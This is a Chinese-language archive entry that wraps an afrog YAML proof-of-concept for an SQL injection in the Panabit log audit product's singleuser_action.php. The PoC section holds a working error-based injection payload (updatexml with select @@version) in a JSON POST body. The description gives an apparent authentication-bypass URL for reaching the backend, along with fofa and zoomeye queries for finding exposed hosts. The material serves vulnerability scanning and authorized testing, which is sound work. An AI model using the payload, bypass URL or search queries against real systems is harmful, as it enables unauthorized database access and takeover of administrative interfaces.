---
title: 'panabit-singleuser-action-sqli: panabit日志审计 singleuser_action.php SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: panabit singleuser action
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-singleuser-action-sqli.yaml
biupoc_url: https://poc.biu.life/ti/-NTdNxSXafSV2L88q9aupTHG4Vx7idYYqcA4I0dHzJvTCLwgt4oARn6_CufBDfbwxQA3jUYFGwAmV3jcWJzsR4SigT7gSFFvl-UEkUgNGquxnaZCiWzw6GOEDC-DnAUOw28D
references:
- https://cn-sec.com/archives/2158629.html
- https://cn-sec.com/archives/2164783.html
- https://stack.chaitin.com/poc/detail/4216
- https://github.com/FeiNiao/Panabit-log-sql
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
---

# panabit-singleuser-action-sqli: panabit日志审计 singleuser_action.php SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-NTdNxSXafSV2L88q9aupTHG4Vx7idYYqcA4I0dHzJvTCLwgt4oARn6_CufBDfbwxQA3jUYFGwAmV3jcWJzsR4SigT7gSFFvl-UEkUgNGquxnaZCiWzw6GOEDC-DnAUOw28D) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：panabit singleuser action
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

panabit日志审计存在 singleuser_action.php SQL注入漏洞
访问 https://x.x.x.x/singlelogin.php?userId=26062 即可进入后台fofa: app="Panabit-Panalog"
zoomeye: app:"Panabit-Panalog"

## PoC

```yaml
id: panabit-singleuser-action-sqli

info:
  name: panabit日志审计 singleuser_action.php SQL注入漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    panabit日志审计存在 singleuser_action.php SQL注入漏洞
    访问 https://x.x.x.x/singlelogin.php?userId=26062 即可进入后台

    fofa: app="Panabit-Panalog"
    zoomeye: app:"Panabit-Panalog"
  tags: panabit,sqli
  created: 2023/10/30

rules:
  r0:
    request:
      method: POST
      path: /singleuser_action.php
      headers:
        Content-Type: application/json
      body: |
        {
            "syncInfo": {
                "operationType": "ADD_USER",
                "user": {
                    "userId": "a' || updatexml(1,concat(0x7e,(select @@version),0x7e),1)and '1'='1%23",
                    "userPwd": "a"
                }
            }
        }
    expression: |
      response.status == 200 &&
      response.body.bcontains(b"XPATH syntax error")
expression: r0()
```

独立文件：[`pocs/2025/2025_panabit-singleuser-action-sqli-panabit日志审计-singleuser-action-php-sql注入漏洞.yaml`](../../pocs/2025/2025_panabit-singleuser-action-sqli-panabit日志审计-singleuser-action-php-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-singleuser-action-sqli.yaml
- https://cn-sec.com/archives/2158629.html
- https://cn-sec.com/archives/2164783.html
- https://stack.chaitin.com/poc/detail/4216
- https://github.com/FeiNiao/Panabit-log-sql
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
